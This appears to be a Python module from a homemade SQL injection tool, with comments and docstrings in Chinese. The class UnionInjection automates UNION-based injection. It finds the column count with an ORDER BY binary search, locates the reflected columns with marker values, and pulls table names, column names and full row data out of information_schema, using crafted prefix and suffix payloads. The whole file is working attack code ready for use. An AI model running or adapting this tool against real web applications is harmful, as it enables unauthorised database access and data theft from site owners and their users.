"""
UNION 注入：列数 → 表名 → 列名 → 数据。

流程：
    1. get_count()      用 order by 二分数出列数；
    2. _find_visible()  用标记值找出哪些列会回显；
    3. get_tables()     union 取 information_schema.tables 里的表名；
    4. get_columns(t)   union 取指定表的列名；
    5. get_data(t, c)   union 取指定表的行数据。

站点差异（数 列数 时用）：
    合法回显数据，非法报错      → 报错 / keyword 都能判断
    合法不回显，非法才回显      → 只能用报错判断
    报错被关掉，只靠数据差异    → 只能用 keyword 判断
    所以先发 order by 1 和 order by 500 探测站点类型，再选判据二分。

使用说明：
    union 取数时 prefix 要用"查不到数据"的值（如 -1'），
    否则原查询的第一行会占住回显位，union 出来的行看不到。

名词说明（与 sqli_blind.py 一致）：
    prefix   闭合原 SQL 语句引号部分的注入前缀，如 -1'
    suffix   注释原查询剩余部分的注释符，如 " -- "
    keyword  判断标志：页面"有数据"时才出现的一段文字

命名说明：
    本文件不使用缩写：parameter / position / expression / valid / invalid。
    标记值形如 zZ0Zz、zZ1Zz，其中 0、1 是列的下标，不是缩写。
"""

import html
import re

import requests

from sqli_blind import COLUMN_SEPARATOR_HEX, SQLInjection

# order by 二分的列数范围
MIN_COLUMN_COUNT = 1
MAX_COLUMN_COUNT = 50
# 用来探测站点类型的两个 order by 值：1 必合法，500 必非法
VALID_PROBE_COLUMN = 1
INVALID_PROBE_COLUMN = 500

# 回显列探测用的标记模板；数字是列下标
MARKER_TEMPLATE = "zZ{index}Zz"

# 结果用两个 ~ 包住，便于正则提取
RESULT_DELIMITER = "~"
RESULT_DELIMITER_HEX = "0x7e"

# 判断页面是否返回 SQL 报错的特征词
ERROR_KEYWORDS = (
    "Unknown column",
    "You have an error in your SQL syntax",
    "error in your SQL",
    "SQL syntax",
    "mysql_",
    "Warning: mysqli",
)

INFORMATION_SCHEMA_TABLES = "information_schema.tables"
INFORMATION_SCHEMA_COLUMNS = "information_schema.columns"

# 三条 union 子查询模板，魔法值集中在这里
TABLE_EXPRESSION_TEMPLATE = (
    "concat({delimiter},(select group_concat(table_name) from {schema} "
    "where table_schema=database()),{delimiter})"
)
COLUMN_EXPRESSION_TEMPLATE = (
    "concat({delimiter},(select group_concat(column_name) from {schema} "
    "where table_name={table_hex}),{delimiter})"
)
DATA_EXPRESSION_TEMPLATE = (
    "concat({delimiter},(select group_concat({columns}) from {table}),{delimiter})"
)


class UnionInjection(SQLInjection):
    """先用 order by 数出列数，再用 union 取表名、列名和数据。"""

    def action(self):
        # 一步完成：列数 → 回显列 → 表名 → 每张表的列名
        column_count = self.get_count()
        if not column_count:
            return None

        visible_columns = self._find_visible(column_count)
        if not visible_columns:
            self.log_error("[-] 没有找到可回显的列，无法进行 union 注入")
            return None
        for column_index in range(len(visible_columns)):
            tables = self.get_tables(column_count, visible_columns[column_index])
            result = {}
            for table in tables:
                result[table] = self.get_columns(table, column_count, visible_columns[column_index])
            # 每张表拼成一行文本存进列表，最后一次性返回
            lines = [f"表名:{table}\n列名:{columns}" for table, columns in result.items()]
            return "\n".join(lines)   # join：用换行把列表里的字符串接成一整段
        return None

    def _ensure_parameter(self):
        # 没锁定参数时默认取第一个；锁定后直接复用
        if self.target_param:
            return self.target_param
        parameter_names = self.get_params_name()
        self.target_param = parameter_names[0]
        if len(parameter_names) > 1:   # 内置函数 len()：判断是否不止一个参数
            self.log_warning(f"URL/POST 里有多个参数 {parameter_names}，默认只用第一个 {self.target_param}")
        return self.target_param

    @staticmethod
    def is_error(text):
        # 只保留 SQL 报错特征，避免正常页面里出现 "MySQL" 被误判
        return any(keyword in text for keyword in ERROR_KEYWORDS)   # 内置函数 any()：任意一个特征命中就算报错

    def _detect_signal(self, parameter):
        # 用 order by 1（必合法）和 order by 500（必非法）判断站点类型
        valid_payload = f"{self.prefix} order by {VALID_PROBE_COLUMN}{self.suffix}"
        invalid_payload = f"{self.prefix} order by {INVALID_PROBE_COLUMN}{self.suffix}"
        try:
            valid_response = self._get(parameter, valid_payload)
            invalid_response = self._get(parameter, invalid_payload)
        except requests.RequestException as exception:
            self.log_error(f"[-] 探测站点类型失败：{exception}")
            return None

        if not self.is_error(valid_response.text) and self.is_error(invalid_response.text):
            self.log_info("[+] 站点类型：报错回显，使用报错判断")
            return "error"

        if (self.keyword
                and self.keyword in valid_response.text
                and self.keyword not in invalid_response.text):
            self.log_info("[+] 站点类型：数据回显，使用判断标志")
            return "keyword"

        self.log_error("[-] order by 1 与 order by 500 的响应没有可用差异")
        return None

    def get_count(self):
        # 二分：合法 → 列数 >= mid → 往大找；非法 → 往小找
        parameter = self._ensure_parameter()
        signal = self._detect_signal(parameter)
        if signal is None:
            return None

        lower_bound = MIN_COLUMN_COUNT
        upper_bound = MAX_COLUMN_COUNT
        answer = 0
        while lower_bound <= upper_bound:
            middle = (lower_bound + upper_bound) // 2
            payload = f"{self.prefix} order by {middle}{self.suffix}"
            self.log_info(f"[+] {payload}")
            try:
                response = self._get(parameter, payload)
            except requests.RequestException as exception:
                self.log_error(f"[-] {exception} {payload}")
                return None

            if signal == "error":
                is_valid = not self.is_error(response.text)   # 不报错就是合法
            else:
                is_valid = self.keyword in response.text      # 判断标志还在就是合法

            if is_valid:
                answer = middle
                lower_bound = middle + 1
            else:
                upper_bound = middle - 1

        self.log_info(f"[+] 列数：{answer}")
        return answer

    def _union_text(self, column_count, position, expression):
        # 把 expression 放到第 position 列，其余列填 NULL，再取回显文本
        parameter = self._ensure_parameter()
        select_columns = ["NULL"] * column_count
        select_columns[position] = expression
        payload = f"{self.prefix} union select {','.join(select_columns)}{self.suffix}"
        self.log_info(f"[+] {payload}")
        return self._get(parameter, payload).text

    @staticmethod
    def _extract(text):
        # 用两个 ~ 包住结果，正则把中间内容抠出来
        delimiter = re.escape(RESULT_DELIMITER)
        match = re.search(f"{delimiter}([^{delimiter}]*){delimiter}", html.unescape(text))
        return match.group(1) if match else None

    def _find_visible(self, column_count):
        # 每一列塞一个独特标记，页面里出现了哪个标记，就说明那一列会回显
        markers = [MARKER_TEMPLATE.format(index=index) for index in range(column_count)]
        expressions = ",".join("0x" + marker.encode().hex() for marker in markers)
        parameter = self._ensure_parameter()
        payload = f"{self.prefix} union select {expressions}{self.suffix}"
        self.log_info(f"[+] {payload}")

        try:
            text = html.unescape(self._get(parameter, payload).text)
        except requests.RequestException as exception:
            self.log_error(f"[-] 探测回显列失败：{exception}")
            return []

        visible_columns = [index for index, marker in enumerate(markers) if marker in text]
        self.log_info(f"[+] 回显列：{visible_columns}")
        return visible_columns

    def get_tables(self, column_count, position):
        # 一次取出所有表名：group_concat(table_name)
        expression = TABLE_EXPRESSION_TEMPLATE.format(
            delimiter=RESULT_DELIMITER_HEX,
            schema=INFORMATION_SCHEMA_TABLES,
        )
        try:
            text = self._union_text(column_count, position, expression)
        except requests.RequestException as exception:
            self.log_error(f"[-] 取表名失败：{exception}")
            return []

        data = self._extract(text)
        tables = [table.strip() for table in (data or "").split(",") if table.strip()]
        self.log_info(f"[+] 表名：{tables}")
        return tables

    def get_columns(self, table, column_count, position):
        # 取指定表的列名；表名用十六进制，避免引号被转义
        table_hexadecimal = "0x" + table.encode().hex()
        expression = COLUMN_EXPRESSION_TEMPLATE.format(
            delimiter=RESULT_DELIMITER_HEX,
            schema=INFORMATION_SCHEMA_COLUMNS,
            table_hex=table_hexadecimal,
        )
        try:
            text = self._union_text(column_count, position, expression)
        except requests.RequestException as exception:
            self.log_error(f"[-] 取列名失败：{exception}")
            return []

        data = self._extract(text)
        columns = [column.strip() for column in (data or "").split(",") if column.strip()]
        self.log_info(f"[+] 表 {table} 的列名：{columns}")
        return columns

    def get_data(self, table, columns, column_count, position):
        # 取数据：多列用 concat_ws(0x3a, 列1, 列2) 拼成 "值1:值2"
        concatenated_columns = f"concat_ws({COLUMN_SEPARATOR_HEX},{','.join(columns)})"
        expression = DATA_EXPRESSION_TEMPLATE.format(
            delimiter=RESULT_DELIMITER_HEX,
            columns=concatenated_columns,
            table=table,
        )
        try:
            text = self._union_text(column_count, position, expression)
        except requests.RequestException as exception:
            self.log_error(f"[-] 取数据失败：{exception}")
            return []

        data = self._extract(text)
        rows = [row for row in (data or "").split(",") if row]
        self.log_info(f"[+] 表 {table} 的数据：{rows}")
        return rows
